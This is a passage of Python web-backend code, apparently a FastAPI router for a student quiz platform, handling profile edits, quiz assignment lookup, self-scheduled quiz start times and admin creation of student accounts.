        quiz = overlay_student_window(quiz, sched)
        if sched:
            quiz["scheduled_start"] = sched.get("access_opens")
        quizzes.append(quiz)
    return quizzes


# ==================================================
# STUDENT SELF-SERVICE: PROFILE + QUIZ SCHEDULING
# ==================================================

async def _assigned_quiz_ids_for_student(student: dict) -> set:
    """Quiz ids currently assigned to this student — same rules as the dashboard."""
    student_id = student.get("student_id")
    year_group = student.get("year_group")
    org_id = student.get("organization_id")
    user_id = str(student.get("_id"))
    level = student.get("level") or extract_level(year_group)
    session_name = student.get("session")

    or_conds = [{"target_type": "everyone"}]
    if year_group:
        or_conds.append({"target_type": "year_group", "target_ids": {"$in": [year_group]}})
    if level and not org_id:
        or_conds.append({
            "target_type": "level",
            "target_ids": {"$in": [level]},
            "session_filter": {"$in": [None, session_name]},
        })
    if session_name:
        or_conds.append({"target_type": "session", "target_ids": {"$in": [session_name]}})
    if org_id:
        or_conds.append({"target_type": "organization", "target_ids": {"$in": [org_id]}})
    or_conds.append({"target_type": "individual", "target_ids": {"$in": [student_id, user_id]}})

    group_ids = [
        str(gid)
        for gid in await db.groups.distinct("_id", {"student_ids": {"$in": [student_id, user_id]}})
    ]
    if group_ids:
        or_conds.append({"target_type": "group", "target_ids": {"$in": group_ids}})

    assignments = await db.quiz_assignments.find(
        {"$or": or_conds}, {"quiz_id": 1, "target_type": 1}
    ).to_list(length=None)
    org_gated = {a["quiz_id"] for a in assignments if a.get("target_type") == "organization"}
    matching = {a["quiz_id"] for a in assignments if a.get("target_type") != "organization"}
    if org_gated:
        from app.services.quiz_schedule import org_scheduled_quiz_ids
        released = await org_scheduled_quiz_ids(org_id)
        oids = [ObjectId(q) for q in org_gated if ObjectId.is_valid(q)]
        async for q in db.quizzes.find({"_id": {"$in": oids}}, {"level": 1}):
            qid = str(q["_id"])
            if qid not in released:
                continue
            if not q.get("level") or q.get("level") == level:
                matching.add(qid)
    return matching


@router.put("/{student_id}/profile")
async def update_student_profile(
    student_id: str,
    payload: StudentProfileUpdate,
    token: dict = Depends(get_current_user),
):
    """A student edits their own contact details / year group from the portal."""
    from app.services.student_accounts import student_public

    student = await require_self_or_admin(student_id, token)

    updates: dict = {}
    if payload.name is not None:
        updates["name"] = payload.name
        parts = payload.name.split(" ", 1)
        updates["first_name"] = parts[0]
        updates["last_name"] = parts[1].strip() if len(parts) > 1 else ""
        # A student's display-name edit never changes their official name.
        # Capture the pre-edit name as the legal name if one wasn't stored.
        if not student.get("legal_name"):
            updates["legal_name"] = student.get("name")
    if payload.phone is not None:
        updates["phone"] = payload.phone.strip() or None
    if payload.state is not None:
        updates["state"] = payload.state.strip() or None
    if payload.city is not None:
        updates["city"] = payload.city.strip() or None
    if payload.image is not None:
        updates["image_url"] = payload.image or None

    # Country and year group decide a student's level — which quizzes they
    # reach and which cohort they're compared with. A school manages its own
    # students' levels; a solo student may correct theirs only until they
    # have taken a quiz. Admins can always change them.
    is_admin = token.get("role") == "admin"
    changes_level = (
        (payload.country is not None and normalize_country(payload.country) != student.get("country"))
        or (payload.year_group is not None and payload.year_group != student.get("year_group"))
    )
    if changes_level and not is_admin:
        if student.get("organization_id"):
            raise HTTPException(
                status_code=403,
                detail="Your school manages your year group. Please ask your coordinator to change it.",
            )
        if await db.submissions.find_one({"student_id": student_id}, {"_id": 1}):
            raise HTTPException(
                status_code=403,
                detail="Your year group can't be changed after you've taken a quiz. Please contact support.",
            )

    country = student.get("country")
    if payload.country is not None:
        normalized = normalize_country(payload.country)
        if not normalized:
            raise HTTPException(status_code=400, detail="Unsupported country.")
        country = normalized
        updates["country"] = normalized

    year_group_source = payload.year_group if payload.year_group is not None else (
        student.get("year_group") if payload.country is not None else None
    )
    if year_group_source:
        try:
            yg = normalize_school_level(country, year_group_source)
        except ValueError as e:
            raise HTTPException(status_code=400, detail=str(e))
        updates["year_group"] = yg
        updates["level"] = extract_level(yg)

    if not updates:
        return {"message": "Nothing to update", "student": student_public(student)}

    updates["updated_at"] = datetime.utcnow()
    await db.users.update_one({"student_id": student_id}, {"$set": updates})
    fresh = await db.users.find_one({"student_id": student_id})
    return {"message": "Profile updated", "student": student_public(fresh)}


@router.get("/{student_id}/schedules")
async def list_student_schedules(student_id: str, token: dict = Depends(get_current_user)):
    """Solo students only — quizzes assigned to them and any start time they've booked."""
    student = await require_self_or_admin(student_id, token)
    if student.get("organization_id"):
        return []

    schedules = {
        s["quiz_id"]: s
        async for s in db.student_quiz_schedules.find({"student_id": student_id})
    }
    submitted = set(await db.submissions.distinct("quiz_id", {"student_id": student_id}))
    quiz_ids = await _assigned_quiz_ids_for_student(student)

    out = []
    for qid in quiz_ids:
        if not ObjectId.is_valid(qid):
            continue
        quiz = await db.quizzes.find_one(
            {"_id": ObjectId(qid)},
            {"title": 1, "access_opens": 1, "access_closes": 1},
        )
        if not quiz:
            continue
        sch = schedules.get(qid)

        out.append({
            "quiz_id": qid,
            "quiz_title": quiz.get("title"),
            "default_opens_at": quiz.get("access_opens"),
            "default_closes_at": quiz.get("access_closes"),
            "scheduled_start": utc_iso(sch.get("opens_at")) if sch else None,
            "is_scheduled": bool(sch),
            "submitted": qid in submitted,
        })
    out.sort(key=lambda q: (q["submitted"], not q["is_scheduled"], q["quiz_title"] or ""))
    return out


@router.post("/{student_id}/schedules")
async def set_student_schedule(
    student_id: str,
    payload: StudentQuizScheduleCreate,
    token: dict = Depends(get_current_user),
):
    student = await require_self_or_admin(student_id, token)
    if student.get("organization_id"):
        raise HTTPException(status_code=403, detail="Your school sets your quiz times.")

    if not ObjectId.is_valid(payload.quiz_id):
        raise HTTPException(status_code=400, detail="Invalid quiz id")
    quiz = await db.quizzes.find_one({"_id": ObjectId(payload.quiz_id)})
    if not quiz:
        raise HTTPException(status_code=404, detail="Quiz not found")

    assigned = await _assigned_quiz_ids_for_student(student)
    if payload.quiz_id not in assigned:
        raise HTTPException(status_code=403, detail="This quiz isn't assigned to you.")

    if await db.submissions.find_one({"student_id": student_id, "quiz_id": payload.quiz_id}):
        raise HTTPException(status_code=409, detail="You've already taken this quiz.")

    start = parse_utc(payload.scheduled_start)
    now = datetime.utcnow()
    if start <= now + timedelta(minutes=1):
        raise HTTPException(status_code=400, detail="Pick a start time in the future.")

    own_open = parse_utc(quiz.get("access_opens"))
    if own_open and start < own_open:
        raise HTTPException(
            status_code=400,
            detail=f"This quiz isn't open until {own_open.isoformat()}.",
        )
    own_close = parse_utc(quiz.get("access_closes"))
    if own_close and start >= own_close:
        raise HTTPException(status_code=400, detail="That's after this quiz closes.")

    start_iso = utc_iso(start)
    await db.student_quiz_schedules.update_one(
        {"student_id": student_id, "quiz_id": payload.quiz_id},
        {
            "$set": {
                "student_id": student_id,
                "quiz_id": payload.quiz_id,
                "opens_at": start_iso,
                "closes_at": None,
                "updated_at": now,
            },
            "$setOnInsert": {"created_at": now},
        },
        upsert=True,
    )
    return {
        "message": "Quiz scheduled",
        "quiz_id": payload.quiz_id,
        "scheduled_start": start_iso,
    }


@router.delete("/{student_id}/schedules/{quiz_id}")
async def clear_student_schedule(
    student_id: str,
    quiz_id: str,
    token: dict = Depends(get_current_user),
):
    await require_self_or_admin(student_id, token)
    res = await db.student_quiz_schedules.delete_one(
        {"student_id": student_id, "quiz_id": quiz_id}
    )
    if not res.deleted_count:
        raise HTTPException(status_code=404, detail="No schedule set for this quiz")
    return {"message": "Schedule cleared — the quiz reverts to its normal window."}


# ==================================================
# ADD STUDENT
# ==================================================

@router.post("/manual-add", status_code=201)
async def admin_add_solo_student(
    payload: AdminSoloStudentCreate,
    admin: dict = Depends(get_current_admin),
):
    """
    Admin adds a solo student directly — same form as the organization portal
    (plus the registration session), but no OTP: the account is active and
    verified immediately. The student still needs paid access (admin can mark
    them paid from the roster).
    """
    from app.services.student_accounts import create_pending_student

    email = payload.email.strip().lower()
    if await db.users.find_one({"email": email}):
        raise HTTPException(status_code=400, detail="A user with this email already exists")

    doc = await create_pending_student(
        first_name=payload.first_name.strip(),
        last_name=payload.last_name.strip(),
        email=email,
        password=payload.password,
        year_group=payload.year_group,
        country=payload.country,
        state=payload.state,
        city=payload.city,
        phone=payload.phone,
        phone_number=payload.phone_number,
        organization_id=None,
        organization_name=None,
        session=(payload.session or "").strip() or None,
        send_email=False,
        require_verification=False,   # no OTP
        licensed=True,
    )

    return {
        "message": "Student added. Mark them as paid from the roster to unlock quizzes.",
        "student_id": doc["student_id"],
        "email": doc["email"],
        "name": doc["name"],
        "year_group": doc["year_group"],
        "session": doc.get("session"),
    }


@router.post("/add")
async def add_student(user: UserCreate, admin: dict = Depends(get_current_admin)):
    """
    Add a new student to the system.
    Superseded by /manual-add for normal use; kept (admin-only) in case
    anything internal still calls this lower-level form.
    """

    existing = await db.users.find_one(
        {
            "email": user.email
        }
    )

    if existing:
        raise HTTPException(
            status_code=400,
            detail="Student already exists"
        )

    student_id = str(uuid4())
    payload = {
        "student_id": student_id,
        "name": f"{user.first_name} {user.last_name}".strip(),
        "email": user.email,
        "password": await asyncio.to_thread(hash_password, user.password),
        "role": "student",
        "student_type": user.student_type,
        "year_group": user.year_group,
        "organization_id": user.organization_id,
        "organization_name": user.organization_name,
        "status": user.status,
        "country": user.country,
        "created_at": datetime.utcnow()
    }

    result = await db.users.insert_one(payload)

    return {
        "message": "Student added successfully",
        "id": str(result.inserted_id),
        "student_id": student_id,
        "email": user.email,
        "name": payload["name"]
    }